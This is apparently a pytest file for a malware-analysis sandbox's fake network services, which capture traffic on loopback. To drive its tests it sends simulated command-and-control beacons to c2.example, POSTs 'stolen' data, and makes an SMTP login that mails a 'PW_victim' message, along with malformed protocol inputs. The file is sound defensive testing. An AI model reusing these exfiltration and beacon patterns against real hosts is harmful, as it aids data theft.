"""Fake service tests: real sockets on loopback addresses and ephemeral ports, with stdlib clients."""
import base64
import http.client
import json
import os
import smtplib
import socket
import ssl
import struct
import time

import pytest

from malloop import fakeservices
from malloop.fakedns import FakeDNS
from malloop.fakeservices import FakeServices, summarize

IP = "127.0.0.1"


@pytest.fixture(autouse=True)
def short_timeouts(monkeypatch):
    monkeypatch.setattr(fakeservices, "IDLE_SECONDS", 1.0)
    monkeypatch.setattr(fakeservices, "RAW_IDLE_SECONDS", 0.2)
    monkeypatch.setattr(fakeservices, "SMTP_GREETING_DELAY", 0.2)


def insecure() -> ssl.SSLContext:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
    return ctx


def serve(smtp=False) -> FakeServices:
    return FakeServices([], [0]) if smtp else FakeServices([0], [])


def start(services: FakeServices, name="c2.example") -> int:
    services.open_for(name, IP)
    return services.listening[-1][1]


def exchange(port: int, data: bytes) -> bytes:
    """Send, then read until the server closes."""
    with socket.create_connection((IP, port), timeout=5) as s:
        s.sendall(data)
        out = b""
        try:
            while chunk := s.recv(4096):
                out += chunk
        except ConnectionError:  # Windows reports an abort where Linux reports a reset
            pass
        return out


def settle(services: FakeServices) -> None:
    """Wait for the handlers to finish by themselves, so leaving the block doesn't cut them off."""
    deadline = time.monotonic() + 5
    while services._active and time.monotonic() < deadline:
        time.sleep(0.01)
    assert not services._active


def test_http_requests_are_captured_with_the_dns_name():
    with serve() as s:
        port = start(s)
        c = http.client.HTTPConnection(IP, port, timeout=5)
        c.request("GET", "/gate.php?id=7", headers={"Host": "c2.example", "User-Agent": "Bot/1.0"})
        r = c.getresponse()
        assert r.status == 200 and b"OK" in r.read()
        c.request("POST", "/up", body=b"\x00\x01stolen", headers={"Host": "c2.example"})  # same connection
        assert c.getresponse().read()
        c.close()
        settle(s)
    (rec,) = s.summary()["connections"]
    assert (rec["protocol"], rec["via_dns"], rec["dst"]) == ("http", "c2.example", f"{IP}:{port}")
    get, post = rec["requests"]
    assert get["url"] == "http://c2.example/gate.php?id=7" and ["User-Agent", "Bot/1.0"] in get["headers"]
    assert post["body"] == {"hex": b"\x00\x01stolen".hex()} and post["body_bytes"] == 8


def test_chunked_body_and_expect_continue():
    with serve() as s:
        port = start(s)
        reply = exchange(port, b"POST /a HTTP/1.1\r\nExpect: 100-continue\r\nTransfer-Encoding: chunked\r\n"
                               b"Connection: close\r\n\r\n4\r\nabcd\r\n3;x=y\r\nefg\r\n0\r\n\r\n")
    assert reply.startswith(b"HTTP/1.1 100 Continue\r\n\r\nHTTP/1.1 200 OK")
    (req,) = s.summary()["connections"][0]["requests"]
    assert req["body"] == {"text": "abcdefg"} and req["url"] == "http://c2.example/a"


def test_https_request_is_decrypted_and_sni_recorded():
    with serve() as s:
        port = start(s)
        with socket.create_connection((IP, port), timeout=5) as raw, \
                insecure().wrap_socket(raw, server_hostname="front.example") as t:
            t.sendall(b"GET /beacon HTTP/1.1\r\nHost: hidden.example\r\nConnection: close\r\n\r\n")
            assert t.recv(100).startswith(b"HTTP/1.1 200")
        settle(s)
    (rec,) = s.summary()["connections"]
    assert rec["tls"]["sni"] == "front.example" and rec["tls"]["version"].startswith("TLS")
    assert rec["requests"][0]["url"] == "https://hidden.example/beacon"


@pytest.mark.parametrize("version", [ssl.TLSVersion.TLSv1_2, ssl.TLSVersion.TLSv1_3])
def test_client_that_rejects_the_certificate_still_leaves_its_sni(version):
    ctx = ssl.create_default_context()
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.maximum_version = version
    with serve() as s:
        port = start(s)
        with socket.create_connection((IP, port), timeout=5) as raw, pytest.raises(ssl.SSLCertVerificationError):
            ctx.wrap_socket(raw, server_hostname="picky.example")
        settle(s)
    (rec,) = s.summary()["connections"]
    assert rec["tls"]["sni"] == "picky.example" and rec["tls"]["error"]


def test_reset_right_after_the_handshake_is_reported_as_a_tls_error():
    """What a rejecting client can look like when its alert is lost to the reset."""
    with serve() as s:
        port = start(s)
        with socket.create_connection((IP, port), timeout=5) as raw:
            t = insecure().wrap_socket(raw, server_hostname="gone.example")
            t.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("hh" if os.name == "nt" else "ii", 1, 0))
            t.close()
        settle(s)
    (rec,) = s.summary()["connections"]
    assert rec["tls"]["sni"] == "gone.example" and rec["tls"]["error"]


def test_tls_without_cryptography_degrades(monkeypatch):
    def missing():
        raise ImportError
    monkeypatch.setattr(fakeservices, "_tls_context", missing)
    with serve() as s:
        port = start(s)
        exchange(port, b"\x16\x03\x01\x00\x05hello")
    out = s.summary()
    assert "cryptography" in out["tls_error"]
    assert "cryptography" in out["connections"][0]["tls"]["error"]
    assert out["connections"][0]["data"]["hex"].startswith("160301")


def test_custom_protocol_keeps_its_opening_bytes():
    with serve() as s:
        port = start(s)
        exchange(port, b"\x00\x00\x00\x08checkin!")
    (rec,) = s.summary()["connections"]
    assert rec["protocol"] == "raw" and bytes.fromhex(rec["data"]["hex"]).endswith(b"checkin!")


def test_smtp_starttls_login_and_message():
    with serve(smtp=True) as s:
        port = start(s, "smtp.example")
        with smtplib.SMTP(IP, port, timeout=5) as c:
            c.starttls(context=insecure())
            c.login("drop@mail.example", "hunter2")
            c.sendmail("drop@mail.example", ["boss@mail.example"], "Subject: PW_victim\r\n\r\n.leading dot\r\nlogs")
        settle(s)
    (rec,) = s.summary()["connections"]
    assert rec["protocol"] == "smtp" and rec["tls"]["version"]
    assert (rec["smtp"]["auth"]["username"], rec["smtp"]["auth"]["password"]) == ("drop@mail.example", "hunter2")
    (msg,) = rec["smtp"]["messages"]
    assert "drop@mail.example" in msg["from"] and "boss@mail.example" in msg["to"][0]
    assert "Subject: PW_victim" in msg["data"]["text"] and "\r\n.leading dot\r\n" in msg["data"]["text"]


def test_smtp_implicit_tls_and_auth_login():
    with serve(smtp=True) as s:
        port = start(s)
        with smtplib.SMTP_SSL(IP, port, timeout=5, context=insecure()) as c:
            c.ehlo()
            assert c.docmd("AUTH", "LOGIN")[0] == 334
            assert c.docmd(base64.b64encode(b"user").decode())[0] == 334
            assert c.docmd(base64.b64encode(b"pass").decode())[0] == 235
        settle(s)
    assert s.summary()["connections"][0]["smtp"]["auth"] == {
        "mechanism": "LOGIN", "username": "user", "password": "pass"}


@pytest.mark.parametrize("data", [
    b"POST / HTTP/1.1\r\nContent-Length: -5\r\n\r\nabc",
    b"POST / HTTP/1.1\r\nContent-Length: 99999999999999999999\r\n\r\nabc",
    b"POST / HTTP/1.1\r\nContent-Length: " + b"9" * 5000 + b"\r\n\r\n",
    b"POST / HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\nzz\r\n",
    b"GET / HTTP/1.1\r\n" + b"A: b\r\n" * 500 + b"\r\n",
    b"GET / HTTP/1.1\r\nX: " + b"a" * 20000,
    b"G" * 50000,
    b"\x16\x03\x01\xff\xffgarbage that is not a ClientHello" * 10,
    b"\n",
    b"",
])
def test_malformed_input_is_contained(data):
    with serve() as s:
        port = start(s)
        exchange(port, data)
        assert exchange(port, b"GET /still-up HTTP/1.0\r\n\r\n").startswith(b"HTTP/1.1 200")
        settle(s)
    bad, good = s.summary()["connections"]
    assert good["requests"][0]["target"] == "/still-up"
    assert len(json.dumps(bad)) < 60000


def test_smtp_garbage_is_contained():
    with serve(smtp=True) as s:
        port = start(s)
        exchange(port, b"\xff\xfe\r\nAUTH PLAIN !!!\r\nDATA\r\nno end")
        exchange(port, b"x" * 20000)
        settle(s)
    first, second = s.summary()["connections"]
    assert first["smtp"]["messages"][0]["data_bytes"] == 0 and second["protocol"] == "smtp"


def test_captured_bytes_are_capped(monkeypatch):
    monkeypatch.setattr(fakeservices, "MAX_BODY_KEPT", 100)
    monkeypatch.setattr(fakeservices, "MAX_KEPT_BYTES", 250)
    monkeypatch.setattr(fakeservices, "MAX_CONN_BYTES", 50000)
    with serve() as s:
        port = start(s)
        for _ in range(3):
            exchange(port, b"POST / HTTP/1.0\r\nContent-Length: 1000\r\n\r\n" + b"a" * 1000)
        exchange(port, b"POST / HTTP/1.0\r\nContent-Length: 200000\r\n\r\n" + b"a" * 60000)
        settle(s)
    reqs = [c["requests"][0] for c in s.records]
    assert reqs[0]["body_bytes"] == 1000 and len(reqs[0]["body"]["text"]) == 100
    assert s._kept <= 250
    assert s.records[-1]["bytes_received"] <= 50000 + 8192


def test_connection_count_is_capped(monkeypatch):
    monkeypatch.setattr(fakeservices, "MAX_CONNECTIONS", 2)
    with serve() as s:
        port = start(s)
        for _ in range(5):
            exchange(port, b"GET / HTTP/1.0\r\n\r\n")
    out = s.summary()
    assert len(out["connections"]) == 2 and out["dropped"] == 3


def test_leaving_the_block_ends_idle_connections_and_listeners(monkeypatch):
    monkeypatch.setattr(fakeservices, "IDLE_SECONDS", 30.0)
    with serve() as s:
        port = start(s)
        idle = socket.create_connection((IP, port), timeout=5)
        while not s._active:
            time.sleep(0.01)
        began = time.monotonic()
    assert time.monotonic() - began < 4 and not any(t.is_alive() for t in s._threads)
    idle.close()
    with pytest.raises(OSError):
        socket.create_connection((IP, port), timeout=1)


def test_unassigned_address_and_wildcard_are_not_served():
    with serve() as s:
        s.open_for("c2.example", "192.0.2.77")
        s.open_for("any.example", "0.0.0.0")
    assert "README" in s.summary()["skipped"] and s.listening == []
    assert summarize(s.summary(), 5000) == s.summary()
    assert "skipped" in FakeServices([], []).summary()


def test_listener_is_up_before_the_dns_answer_arrives(monkeypatch):
    monkeypatch.setattr("malloop.fakedns.sinkhole_for", lambda name: IP)
    query = struct.pack(">HHHHHH", 1, 0x0100, 1, 0, 0, 0) + b"\x02c2\x07example\x00" + struct.pack(">HH", 1, 1)
    with serve() as s, FakeDNS(IP, 0, on_answer=s.open_for) as dns, \
            socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as c:
        c.settimeout(5)
        c.sendto(query, (IP, dns.port))
        assert socket.inet_ntoa(c.recv(512)[-4:]) == IP
        assert exchange(s.listening[0][1], b"GET / HTTP/1.0\r\n\r\n").startswith(b"HTTP/1.1 200")
    assert s.summary()["connections"][0]["via_dns"] == "c2.example"


def test_summary_counts_beacons_and_stays_within_its_budget():
    def conn(path, body=""):
        return {"dst": "192.0.2.5:80", "via_dns": "c2.example", "protocol": "http", "src_port": 1, "requests": [
            {"method": "POST", "target": path, "url": "http://c2.example" + path, "headers": [["Host", "c2.example"]],
             "body_bytes": len(body), "body": {"text": body}}]}

    services = {"listening": ["192.0.2.5:80"], "dropped": 0,
                "connections": [conn("/beacon")] * 50 + [conn(f"/{i}", "z" * 9000) for i in range(100)]}
    out = summarize(services, 5000)
    assert out["captured"][0]["url"].endswith("/beacon") and out["captured"][0]["count"] == 50
    assert out["connection_count"] == 150 and out["omitted"] == 101 - len(out["captured"]) > 0
    assert len(json.dumps(out)) < 6000
